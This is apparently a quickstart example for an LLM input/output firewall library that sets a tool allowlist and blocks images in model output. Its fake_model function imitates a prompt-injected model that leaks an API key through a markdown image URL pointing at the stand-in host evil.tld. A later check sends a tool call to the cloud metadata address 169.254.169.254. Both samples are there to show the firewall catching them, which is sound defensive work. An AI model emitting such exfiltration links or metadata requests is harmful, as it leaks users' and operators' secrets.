"""Wire the firewall around any LLM call. No SDK required: `complete` is a plain function.

Run: python examples/quickstart.py
"""

from llm_io_firewall import Firewall, Policy, ToolRule
from llm_io_firewall.wrap import guarded_complete

# A policy for a customer-support assistant that may only call two tools.
policy = Policy(
    allow_images_in_output=False,          # block tracking-pixel exfiltration
    default_tool_allowed=False,            # allowlist tools
    tools={
        "search_docs": ToolRule("search_docs", max_arg_len=200),
        "fetch_url": ToolRule("fetch_url", url_arg_hosts={"url": ["docs.example.com"]}),
    },
)
fw = Firewall(policy)


def fake_model(messages):
    """Stand-in for an OpenAI/Anthropic call. Pretend the model was prompt-injected
    and tries to leak a key through a markdown image."""
    return ("Here is your answer. "
            "![logo](https://evil.tld/p.png?k=sk-ant-api03-" + "x" * 40 + ")")


messages = [
    {"role": "system", "content": "You are a support assistant."},
    {"role": "user", "content": "How do I reset my password?"},
]

safe_text, in_result, out_result = guarded_complete(fw, messages, fake_model)
print("input action :", in_result.action.value)
print("output action:", out_result.action.value)
print("safe text    :", safe_text)
print("detections   :", [d.rule for d in out_result.detections])

print("\n-- a tool call to a disallowed host --")
r = fw.check_tool_call("fetch_url", {"url": "http://169.254.169.254/latest/meta-data/"})
print(r.action.value, [d.message for d in r.detections])
